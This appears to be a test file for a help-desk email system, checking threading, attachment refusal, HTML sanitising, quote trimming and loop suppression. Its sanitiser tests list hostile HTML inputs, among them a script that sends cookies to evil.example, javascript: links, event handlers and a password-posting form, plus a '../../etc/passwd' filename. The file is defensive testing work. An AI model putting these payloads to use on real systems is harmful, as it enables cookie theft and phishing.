import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { boot, type Booted } from "./helper";

let t: Booted;
beforeAll(async () => { t = await boot(); });
afterAll(async () => { await t.stop(); });

const conv = async (id: number) => (await t.call(t.cookieA, `/api/desk/conversations/${id}`)).body;
const b64 = (s: string | Uint8Array) => Buffer.from(s).toString("base64");

describe("email threading (task 78)", () => {
  const cases: Array<{ name: string; first: Record<string, unknown>; second: Record<string, unknown>; same: boolean }> = [
    { name: "a reply that names our mail in In-Reply-To joins its ticket, even with a new subject", first: { from: "th1@example.com", subject: "Order 5512", text: "Where is it?", messageId: "<a1@mail.example.com>" }, second: { from: "th1@example.com", subject: "Completely different words", text: "Any news?", inReplyTo: "<a1@mail.example.com>" }, same: true },
    { name: "a reply found only through References joins its ticket", first: { from: "th2@example.com", subject: "Bent wheel", text: "It is bent.", messageId: "<b1@mail.example.com>" }, second: { from: "th2@example.com", subject: "Re: something", text: "Photos attached.", references: "<zzz@other.example.com> <b1@mail.example.com>" }, same: true },
    { name: "a colleague of the customer replying into the thread joins it, though the sender differs", first: { from: "th3@example.com", subject: "Fleet order", text: "We need ten bikes.", messageId: "<c1@mail.example.com>" }, second: { from: "th3-boss@example.com", subject: "Re: Fleet order", text: "Make it twelve.", inReplyTo: "<c1@mail.example.com>" }, same: true },
    { name: "with no thread headers, the same sender and the same subject (Re: and Fwd: aside) is one ticket", first: { from: "th4@example.com", subject: "Squeaky brakes", text: "They squeak." }, second: { from: "th4@example.com", subject: "RE: Fwd: squeaky   brakes", text: "Still squeaking." }, same: true },
    { name: "the same sender with a different subject is a new ticket", first: { from: "th5@example.com", subject: "Squeaky brakes", text: "They squeak." }, second: { from: "th5@example.com", subject: "Invoice copy", text: "Please send my invoice." }, same: false },
    { name: "a different sender with the same subject and no thread headers is a new ticket", first: { from: "th6@example.com", subject: "Question", text: "First person." }, second: { from: "th6-other@example.com", subject: "Question", text: "Second person." }, same: false },
    { name: "a mail with no subject joins the sender's latest ticket", first: { from: "th7@example.com", subject: "Lights", text: "Do you sell lights?" }, second: { from: "th7@example.com", text: "Front and rear." }, same: true },
    { name: "a thread header we do not know falls back to sender and subject", first: { from: "th8@example.com", subject: "Saddle", text: "Too hard." }, second: { from: "th8@example.com", subject: "Re: Saddle", text: "Any softer ones?", inReplyTo: "<never-seen@elsewhere.example.com>" }, same: true },
  ];
  for (const c of cases) it(c.name, async () => {
    const a = (await t.mailIn(c.first)).body.conversationId, b = (await t.mailIn(c.second)).body.conversationId;
    expect(b === a, `${a} vs ${b}`).toBe(c.same);
  });

  it("a closed ticket is not joined by subject alone, but a true reply to it reopens it", async () => {
    const a = (await t.mailIn({ from: "th9@example.com", subject: "Pedals", text: "Loose pedal.", messageId: "<p1@mail.example.com>" })).body.conversationId;
    await t.call(t.cookieA, `/api/desk/conversations/${a}/status`, { status: "closed" });
    const b = (await t.mailIn({ from: "th9@example.com", subject: "Pedals", text: "A new pedal problem." })).body.conversationId;
    expect(b).not.toBe(a);
    const c = (await t.mailIn({ from: "th9@example.com", subject: "Re: Pedals", text: "About the first one again.", inReplyTo: "<p1@mail.example.com>" })).body.conversationId;
    expect(c).toBe(a);
    expect((await t.rowsA(`SELECT status FROM conversations WHERE id = $1`, [a]))[0].status).toBe("waiting_us");
  });

  it("a reply to a mail we sent finds its ticket by our own Message-ID", async () => {
    (await import("../src/server/carriers")).setCarrierForTests(null);
    const a = (await t.mailIn({ from: "th10@example.com", subject: "Chain", text: "Can I return an unused item?" })).body.conversationId;
    await t.call(t.cookieA, `/api/desk/conversations/${a}/reply`, { body: "Yes, within 30 days." });
    const sent = (await t.rowsA(`SELECT headers FROM outbox WHERE recipient = 'th10@example.com' ORDER BY id DESC LIMIT 1`))[0].headers;
    expect(sent["Message-ID"]).toMatch(/^<[^@\s]+@[^>\s]+>$/);
    const b = (await t.mailIn({ from: "th10@example.com", subject: "A wholly new subject line", text: "Thanks!", inReplyTo: sent["Message-ID"] })).body.conversationId;
    expect(b).toBe(a);
  });

  it("threads never cross accounts: account B replying with one of A's ids starts its own ticket", async () => {
    await t.mailIn({ from: "th11@example.com", subject: "Bell", text: "A bell question.", messageId: "<shared@mail.example.com>" });
    const { inboxAddressFor } = await import("../src/server/emailAddress");
    const r = await t.mailIn({ to: inboxAddressFor({ id: t.accountB, name: t.DEMO.b.name }), from: "th11@example.com", subject: "Re: Bell", text: "Wrong shop?", inReplyTo: "<shared@mail.example.com>" });
    expect((await t.rowsB(`SELECT 1 FROM conversations WHERE id = $1`, [r.body.conversationId])).length).toBe(1);
    expect((await t.rowsA(`SELECT 1 FROM conversations WHERE id = $1 AND visitor_email = 'th11@example.com' AND subject = 'Re: Bell'`, [r.body.conversationId])).length).toBe(0);
  });

  it("reads message ids however a header writes them", async () => {
    const { messageIds, normalSubject } = await import("../src/server/emailParse");
    expect(messageIds("<a@x.example> <b@y.example>\n <a@x.example>")).toEqual(["<a@x.example>", "<b@y.example>"]);
    expect(messageIds("bare-id@x.example")).toEqual(["<bare-id@x.example>"]);
    expect(messageIds(["<a@x.example>", "<c@z.example>"])).toEqual(["<a@x.example>", "<c@z.example>"]);
    expect(messageIds(undefined)).toEqual([]); expect(messageIds("two words")).toEqual([]);
    for (const s of ["Re: Hello", "RE: re: FW: Hello", "Fwd: Hello", "AW: Hello", "Re[2]: Hello", "  hello  "]) expect(normalSubject(s), s).toBe("hello");
    expect(normalSubject("Regarding hello")).toBe("regarding hello"); expect(normalSubject(null)).toBe("");
  });
});

describe("attachments in (task 79)", () => {
  it("keeps a customer's files with the message and hands them over only as a download", async () => {
    const r = await t.mailIn({ from: "att1@example.com", subject: "Receipt", text: "My receipt is attached.", attachments: [{ filename: "receipt.pdf", mime: "application/pdf", content: b64("%PDF-1.4 pretend") }, { filename: "photo of bike.jpg", mime: "image/jpeg", content: b64(new Uint8Array([255, 216, 255, 1, 2, 3])) }] });
    const m = (await conv(r.body.conversationId)).messages[0];
    expect(m.files.map((f: any) => [f.filename, f.mime, f.size])).toEqual([["receipt.pdf", "application/pdf", 16], ["photo of bike.jpg", "image/jpeg", 6]]);
    const res = await fetch(`${t.base}/api/desk/attachments/${m.files[0].id}`, { headers: { cookie: t.cookieA } });
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("application/octet-stream");
    expect(res.headers.get("content-disposition")).toBe('attachment; filename="receipt.pdf"');
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    expect(await res.text()).toBe("%PDF-1.4 pretend");
    expect((await fetch(`${t.base}/api/desk/attachments/${m.files[0].id}`, { headers: { cookie: t.cookieB } })).status).toBe(404);
    expect((await fetch(`${t.base}/api/desk/attachments/${m.files[0].id}`)).status).toBe(401);
  });

  it("refuses programs, files that are too large, empty or nameless, and files beyond the count limit; the message says which", async () => {
    const { MAX_ATTACHMENT_BYTES } = await import("../src/server/emailParse");
    const r = await t.mailIn({ from: "att2@example.com", text: "Several files.", attachments: [
      { filename: "invoice.pdf.exe", content: b64("MZ") }, { filename: "macro.docm", content: b64("x") }, { filename: "run.SH", content: b64("x") },
      { filename: "empty.txt", content: "" }, { filename: "", content: b64("x") }, { filename: "ok.txt", content: b64("fine") },
    ] });
    expect(r.body.refusedFiles.length).toBe(5);
    const m = (await conv(r.body.conversationId)).messages[0];
    expect(m.files.map((f: any) => f.filename)).toEqual(["ok.txt"]);
    expect(m.note).toMatch(/Not kept: invoice\.pdf\.exe \(that kind of file can run as a program\)/);
    expect((await t.rowsA(`SELECT 1 FROM audit WHERE conversation_id = $1 AND action = 'attachment_refused'`, [r.body.conversationId])).length).toBe(1);
    const { attachmentRefusal, safeFilename } = await import("../src/server/emailParse");
    expect(attachmentRefusal({ filename: "big.zip", size: MAX_ATTACHMENT_BYTES + 1 })).toMatch(/over 10 MB/);
    expect(attachmentRefusal({ filename: "fine.zip", size: MAX_ATTACHMENT_BYTES })).toBeNull();
    expect(safeFilename("../../etc/passwd")).toBe("__.._etc_passwd"); expect(safeFilename('a"b<c>.txt')).toBe("a_b_c_.txt"); expect(safeFilename("")).toBe("file");
    const many = await t.mailIn({ from: "att3@example.com", text: "Twelve files.", attachments: Array.from({ length: 12 }, (_, i) => ({ filename: `f${i}.txt`, content: b64("x") })) });
    expect((await conv(many.body.conversationId)).messages[0].files.length).toBe(10);
    expect(many.body.refusedFiles.length).toBe(2);
  });
});

describe("safe display of HTML mail (task 80)", () => {
  const HOSTILE: Array<[string, string]> = [
    ["a script tag", `<p>Hello</p><script>fetch("https://evil.example/steal?c=" + document.cookie)</script>`],
    ["an event handler", `<p onclick="alert(1)" onmouseover="alert(2)">Click me</p>`],
    ["a javascript link", `<a href="javascript:alert(1)">free bikes</a>`],
    ["a javascript link with odd spacing and case", `<a href=" JaVa\tScRiPt:alert(1)">x</a>`],
    ["a data link", `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`],
    ["a tracking pixel", `<img src="https://tracker.example/open.gif?id=42" width="1" height="1">`],
    ["an image with an error handler", `<img src=x onerror="alert(1)">`],
    ["an iframe", `<iframe src="https://evil.example"></iframe>`],
    ["a form that posts a password", `<form action="https://evil.example/login"><input name="password"><button>Sign in</button></form>`],
    ["a style that loads a remote file", `<style>@import url("https://evil.example/x.css"); body { background: url(https://evil.example/y.png) }</style><p style="background:url(https://evil.example/z.png)">Hi</p>`],
    ["an svg with a script", `<svg><script>alert(1)</script><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>`],
    ["a meta refresh", `<meta http-equiv="refresh" content="0;url=https://evil.example">`],
    ["a base tag", `<base href="https://evil.example/"><a href="/login">sign in</a>`],
    ["an object and an embed", `<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/y.swf">`],
    ["a broken tag that hides a script", `<p>ok</p><scr<script>ipt>alert(1)</scr</script>ipt>`],
    ["an unclosed script", `<p>before</p><script>alert(1)`],
    ["a link with a vbscript address", `<a href="vbscript:msgbox(1)">x</a>`],
    ["a srcdoc frame", `<iframe srcdoc="<script>alert(1)</script>"></iframe>`],
  ];
  it("nothing that can run, load or post survives, for every hostile mail in the set", async () => {
    const { sanitizeHtml } = await import("../src/server/emailParse");
    for (const [name, html] of HOSTILE) {
      const out = sanitizeHtml(html);
      expect(out, name).not.toMatch(/<\s*(script|style|iframe|object|embed|svg|form|input|button|meta|base|link|img)\b/i);
      expect(out, name).not.toMatch(/\son[a-z]+\s*=/i);
      expect(out, name).not.toMatch(/(javascript|vbscript|data)\s*:/i);
      expect(out, name).not.toMatch(/\b(src|style|action|srcdoc|xlink:href)\s*=/i);
      expect(out, name).not.toMatch(/evil\.example|tracker\.example/);
      // Every attribute left in the output is an href, rel or target on a link.
      for (const tag of out.match(/<[a-z0-9]+\s[^>]*>/gi) ?? []) expect(tag, name).toMatch(/^<a href="(https?:\/\/|mailto:)[^"]*" rel="noopener noreferrer nofollow" target="_blank">$/);
    }
  });

  it("keeps the words, the shape and honest links, and shows a picture as a word", async () => {
    const { sanitizeHtml, safeHref } = await import("../src/server/emailParse");
    expect(sanitizeHtml(`<div class="x"><p>Hello <b>there</b>,<br>see <a href="https://example.com/a?b=1&c=2" onclick="x()">our page</a> or <a href="mailto:shop@example.com">write</a>.</p><ul><li>one<li>two</ul><img src="cid:logo" alt="Our logo"></div>`))
      .toBe(`<div><p>Hello <b>there</b>,<br>see <a href="https://example.com/a?b=1&amp;c=2" rel="noopener noreferrer nofollow" target="_blank">our page</a> or <a href="mailto:shop@example.com" rel="noopener noreferrer nofollow" target="_blank">write</a>.</p><ul><li>one</li><li>two</li></ul>[picture: Our logo]</div>`);
    expect(sanitizeHtml(`5 < 6 & "quotes" <unknown>kept text</unknown>`)).toBe(`5 &lt; 6 &amp; &quot;quotes&quot; kept text`);
    expect(sanitizeHtml(`<b><i>never closed`)).toBe(`<b><i>never closed</i></b>`);
    expect(safeHref("https://example.com")).toBe("https://example.com"); expect(safeHref("//example.com")).toBeNull(); expect(safeHref("/relative")).toBeNull(); expect(safeHref(undefined)).toBeNull();
  });

  it("an HTML mail is stored cleaned, its words are searchable as text, and the visitor-facing chat read never carries it", async () => {
    const r = await t.mailIn({ from: "html1@example.com", subject: "Styled", html: `<p>Can I <b>return</b> an unused item?</p><script>alert(1)</script><img src="https://tracker.example/p.gif">` });
    const m = (await conv(r.body.conversationId)).messages[0];
    expect(m.body).toBe("Can I return an unused item?");
    expect(m.html_safe).toBe("<p>Can I <b>return</b> an unused item?</p>[picture]");
    expect((await t.waitingDraft(r.body.conversationId)).body).toContain("30 days");
    const page = await (await fetch(`${t.base}/app.js`)).text();
    expect(page).toMatch(/sandbox/);
  });
});

describe("quoted text and signatures (task 81)", () => {
  const SET: Array<[string, string, string]> = [
    ["a reply above an 'On ... wrote:' block", "Yes please, Thursday works.\n\nOn Mon, 4 Jan 2027 at 10:02, Harbor Bikes <shop@example.com> wrote:\n> Would Thursday suit you?\n> Harbor Bikes", "Yes please, Thursday works."],
    ["a reply above an Outlook header block", "That is fine.\n\nFrom: Harbor Bikes <shop@example.com>\nSent: Monday, January 4, 2027 10:02\nTo: Ana\nSubject: Re: Service\n\nWould Thursday suit you?", "That is fine."],
    ["a reply above an Original Message line", "OK.\n\n-----Original Message-----\nFrom: shop@example.com\nWould Thursday suit you?", "OK."],
    ["a standard signature mark", "Can I return an unused item?\n\n-- \nAna Reis\nHead of Cycling\n+1 202 555 0147", "Can I return an unused item?"],
    ["a phone signature", "Is my bike ready?\n\nSent from my iPhone", "Is my bike ready?"],
    ["a trailing block of quoted lines", "Thanks, got it.\n\n> We have posted your part.\n> Harbor Bikes\n", "Thanks, got it."],
    ["a German reply header", "Danke!\n\nAm 04.01.2027 um 10:02 schrieb Harbor Bikes:\n> Passt Donnerstag?", "Danke!"],
    ["a line that merely starts with From: in ordinary prose is kept", "From: what I can tell, the wheel is bent.\nCan you fix it?", "From: what I can tell, the wheel is bent.\nCan you fix it?"],
    ["a quote in the middle with words after it is kept whole", "> you asked for the size\nIt is a medium.\nThanks", "> you asked for the size\nIt is a medium.\nThanks"],
    ["a mail that is only a quote keeps its text rather than going empty", "> Would Thursday suit you?", "> Would Thursday suit you?"],
    ["a plain mail is untouched", "Hello,\n\nDo you ship parts?\n\nThanks,\nAna", "Hello,\n\nDo you ship parts?\n\nThanks,\nAna"],
  ];
  it("keeps the customer's own words and sets the rest aside, for every mail in the set", async () => {
    const { trimQuoted } = await import("../src/server/emailParse");
    for (const [name, text, want] of SET) expect(trimQuoted(text).visible, name).toBe(want);
    expect(trimQuoted("New words.\n\nOn Monday Bob wrote:\n> old words").hidden).toBe("On Monday Bob wrote:\n> old words");
  });

  it("words typed between or below quoted lines are the customer's own: they are kept, read, and a request to stop in them counts", async () => {
    const { trimQuoted } = await import("../src/server/emailParse");
    const text = "Hi, see below.\n\nSent from my iPhone\n\nOn Tue, 1 Dec 2026 Harbor Bikes wrote:\n> Is the frame blue?\nYes, blue.\n> Anything else?\nNo, and please stop emailing me.\n\n> An older line";
    expect(trimQuoted(text).visible).toBe(text.replace("\n\n> An older line", ""));
    // A signature below the quote is not an answer.
    expect(trimQuoted("Thanks!\n\nOn Monday Bob wrote:\n> old words\n\n-- \nJo").visible).toBe("Thanks!");
    await t.mailIn({ from: "below@example.com", subject: "Re: Frame", text });
    expect((await t.rowsA(`SELECT opt_out_email FROM customers WHERE email = 'below@example.com'`))[0].opt_out_email).toBe(true);
  });

  it("the draft answers the new words, not the quoted thread, and the full mail is still kept", async () => {
    const r = await t.mailIn({ from: "quote1@example.com", subject: "Re: Service", text: "How long is the frame warranty?\n\nOn Mon, 4 Jan 2027 at 10:02, Harbor Bikes <shop@example.com> wrote:\n> You can return an unused item within 30 days.\n> We ship parts and accessories." });
    const m = (await conv(r.body.conversationId)).messages[0];
    expect(m.body).toBe("How long is the frame warranty?");
    expect(m.full_body).toContain("> You can return an unused item within 30 days.");
    const d = await t.waitingDraft(r.body.conversationId);
    expect(d.body).toContain("five year warranty"); expect(d.body).not.toContain("30 days");
  });
});

describe("automatic mail and mail loops are never answered (task 86)", () => {
  const AUTO: Array<[string, Record<string, unknown>]> = [
    ["an out-of-office reply", { from: "ooo@example.com", text: "I am away until Monday.", headers: { "auto-submitted": "auto-replied" } }],
    ["a generated notice", { from: "notice@example.com", text: "Your order has shipped.", headers: { "Auto-Submitted": "auto-generated" } as Record<string, unknown> }],
    ["bulk mail", { from: "news@example.com", text: "Our winter sale starts now.", headers: { precedence: "bulk" } }],
    ["a mailing list", { from: "list@example.com", text: "Digest number 12.", headers: { "list-id": "<riders.example.com>" } }],
    ["a vendor autoreply header", { from: "vendor@example.com", text: "We got your message.", headers: { "x-autoreply": "yes" } }],
    ["a no-reply sender", { from: "No Reply <no-reply@example.com>", text: "Do not reply to this address." }],
    ["a bounce from a mail system", { from: "MAILER-DAEMON@example.com", text: "Delivery has failed." }],
    ["a mail carrying our own loop mark", { from: "echo@example.com", text: "Thanks for getting in touch.", headers: { "x-inbox-loop": "1" } }],
  ];
  it("each kind of automatic mail is filed with the reason and gets no draft", async () => {
    for (const [name, mail] of AUTO) {
      const headers = Object.fromEntries(Object.entries((mail.headers ?? {}) as Record<string, unknown>).map(([k, v]) => [k.toLowerCase(), v]));
      const r = await t.mailIn({ ...mail, headers });
      expect(r.body.drafted, name).toBe(false);
      expect((await t.rowsA(`SELECT 1 FROM drafts WHERE conversation_id = $1`, [r.body.conversationId])).length, name).toBe(0);
      expect((await conv(r.body.conversationId)).messages[0].note, name).toMatch(/^No draft: /);
    }
  });

  it("an ordinary mail with 'Auto-Submitted: no' is answered", async () => {
    expect((await t.mailIn({ from: "human@example.com", text: "Do you ship parts?", headers: { "auto-submitted": "no" } })).body.drafted).toBe(true);
  });

  it("our own mail coming back is a loop, whatever its headers say", async () => {
    (await import("../src/server/carriers")).setCarrierForTests(null);
    const a = (await t.mailIn({ from: "loop1@example.com", subject: "Tyres", text: "Can I return an unused item?" })).body.conversationId;
    await t.call(t.cookieA, `/api/desk/conversations/${a}/reply`, { body: "Yes, within 30 days." });
    const ours = (await t.rowsA(`SELECT headers FROM outbox WHERE recipient = 'loop1@example.com' ORDER BY id DESC LIMIT 1`))[0].headers["Message-ID"];
    const back = await t.mailIn({ from: "loop1@example.com", subject: "Re: Tyres", text: "Yes, within 30 days.", messageId: ours });
    expect(back.body).toMatchObject({ drafted: false, why: "our own mail came back (a mail loop)" });
  });

  it("a burst of mails from one sender stops getting drafts, and nothing is ever sent by itself", async () => {
    const { LOOP_MAILS } = await import("../src/server/inbound");
    const out: boolean[] = [];
    for (let i = 0; i < LOOP_MAILS + 2; i++) out.push((await t.mailIn({ from: "burst@example.com", text: `Automatic acknowledgement number ${i}. Can I return an unused item?` })).body.drafted);
    expect(out).toEqual([...Array(LOOP_MAILS).fill(true), false, false]);
    expect((await t.rowsA(`SELECT 1 FROM outbox WHERE recipient = 'burst@example.com'`)).length).toBe(0);
  });
});
